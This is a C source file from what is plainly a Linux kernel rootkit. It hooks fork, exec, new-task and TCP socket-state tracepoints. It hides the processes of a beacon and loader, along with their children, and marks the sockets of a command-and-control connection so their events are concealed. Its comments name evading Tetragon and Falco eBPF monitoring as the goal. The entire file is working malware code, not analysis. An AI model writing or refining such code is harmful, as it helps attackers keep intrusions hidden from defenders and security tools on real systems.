#include "../include/core.h"
#include "../include/trace.h"
#include "../include/hidden_pids.h"
#include "../ftrace/hook_helper.h"
#include <linux/binfmts.h>
#include <net/sock.h>

static struct tracepoint *tp_sched_exec;

notrace static void on_exec_handler(void *data, struct task_struct *p,
                                    pid_t old_pid,
                                    struct linux_binprm *bprm)
{
    /* v8.8 (C2-F4): add .cache_ld PID to hidden list at exec time, before
     * the audit exit path fires. This fixes the UMH_NO_WAIT timing race
     * where disable_umh_bypass() already decremented the counter before
     * kmod_wq called call_usermodehelper_exec_async. */
    if (bprm && bprm->filename && strstr(bprm->filename, ".cache_"))
        add_hidden_pid(p->pid);
}

static struct tracepoint *tp_sched_fork;
static struct tracepoint *tp_task_newtask;   /* Tetragon/Falco primary hook */
static struct tracepoint *tp_inet_sock_set_state; /* TCP state events */
static int (*_probe_register)(struct tracepoint *, void *, void *);
static int (*_probe_unregister)(struct tracepoint *, void *, void *);

notrace static void on_fork_handler(void *data, struct task_struct *parent, struct task_struct *child)
{
    if (is_hidden_pid(parent->pid) || is_hidden_pid(parent->tgid) ||
        is_child_pid(parent->pid) || is_child_pid(parent->tgid)) {
        add_child_pid(child->pid);
        add_child_pid(child->tgid);
    }
}

/* task_newtask fires at the kernel level before sched_process_fork.
 * Tetragon and Falco hook this to track process/kthread creation.
 * We hide the new task IMMEDIATELY if its parent is hidden — this
 * closes the window between task creation and PID hiding in the kthread.
 *
 * Signature: (void *data, struct task_struct *task, u64 clone_flags)
 * Works on 4.4+ (clone_flags type varies, use unsigned long for compat). */
notrace static void on_task_newtask(void *data, struct task_struct *task,
                                     unsigned long clone_flags)
{
    /* Hide the new task if its parent is hidden.
     * This covers: beacon kthread, UMH loader process, any child of hidden proc. */
    if (task && task->real_parent) {
        if (is_hidden_pid(task->real_parent->pid) ||
            is_hidden_pid(task->real_parent->tgid) ||
            is_child_pid(task->real_parent->pid)) {
            add_hidden_pid(task->pid);
            add_hidden_pid(task->tgid);
        }
    }
}

/* on_inet_sock_state: suppress TCP ESTABLISHED/CLOSE events for the C2
 * socket by marking sk->sk_mark = NCH_SK_MARK when the destination IP:port
 * matches nch_c2_daddr/nch_c2_dport (stored in icmp.c before loader exec).
 * Falco attaches eBPF programs to this tracepoint; the event fires in softirq
 * context where current->pid is NOT the C2 process, so PID-based hooks in
 * hook_bpf_trace_run / hook_trace_call_bpf miss it.  The sk_mark persists on
 * the socket and is checked by hiding_tcp.c:should_hide_sock(). */
notrace static void on_inet_sock_state(void *data, const struct sock *sk,
                                       int oldstate, int newstate)
{
    struct inet_sock *inet;
    u32 c2addr;
    u16 c2port;

    (void)data; (void)oldstate;
    if (!sk) return;
    if (sk->sk_family != AF_INET) return;
    if (newstate != TCP_ESTABLISHED && newstate != TCP_CLOSE) return;

    c2addr = READ_ONCE(nch_c2_daddr);
    c2port = READ_ONCE(nch_c2_dport);
    if (!c2addr || !c2port) return;

    /* Kernel 6.8 TP_PROTO is (const struct sock *sk, int oldstate,
     * int newstate) — THREE arguments. The ten-argument form read
     * sport/dport/family/daddr out of the arg registers, where they are
     * not present, so `family != AF_INET` rejected nearly every event and
     * the mark was never written (r46: SO_MARK 0 on both ends while ftrace
     * showed the tracepoint firing). Read everything from the sock.
     * inet_daddr/inet_dport are network byte order, the same form as
     * nch_c2_daddr/nch_c2_dport. */
    inet = inet_sk(sk);
    if ((inet->inet_daddr == c2addr && inet->inet_dport == c2port) ||
        (inet->inet_saddr == c2addr && inet->inet_sport == c2port))
        WRITE_ONCE(((struct sock *)(uintptr_t)sk)->sk_mark,
                   READ_ONCE(((struct sock *)(uintptr_t)sk)->sk_mark) |
                   NCH_SK_MARK);
}

notrace int trace_pid_init(void)
{
    _probe_register = (void *)resolve_sym("tracepoint_probe_register");
    _probe_unregister = (void *)resolve_sym("tracepoint_probe_unregister");
    tp_sched_fork = (void *)resolve_sym("__tracepoint_sched_process_fork");

    if (tp_sched_fork && _probe_register)
        _probe_register(tp_sched_fork, on_fork_handler, NULL);

    tp_sched_exec = (void *)resolve_sym("__tracepoint_sched_process_exec");
    if (tp_sched_exec && _probe_register)
        _probe_register(tp_sched_exec, on_exec_handler, NULL);

    /* task_newtask: hide tasks from hidden parents before BPF/Tetragon sees them */
    tp_task_newtask = (void *)resolve_sym("__tracepoint_task_newtask");
    if (tp_task_newtask && _probe_register)
        _probe_register(tp_task_newtask, on_task_newtask, NULL);

    /* inet_sock_set_state: suppress TCP events from hidden processes */
    tp_inet_sock_set_state = (void *)resolve_sym("__tracepoint_inet_sock_set_state");
    if (tp_inet_sock_set_state && _probe_register)
        _probe_register(tp_inet_sock_set_state, on_inet_sock_state, NULL);

    return 0;
}

notrace void trace_pid_cleanup(void)
{
    if (tp_sched_fork && _probe_unregister)
        _probe_unregister(tp_sched_fork, on_fork_handler, NULL);
    if (tp_sched_exec && _probe_unregister)
        _probe_unregister(tp_sched_exec, on_exec_handler, NULL);
    if (tp_task_newtask && _probe_unregister)
        _probe_unregister(tp_task_newtask, on_task_newtask, NULL);
    if (tp_inet_sock_set_state && _probe_unregister)
        _probe_unregister(tp_inet_sock_set_state, on_inet_sock_state, NULL);
}
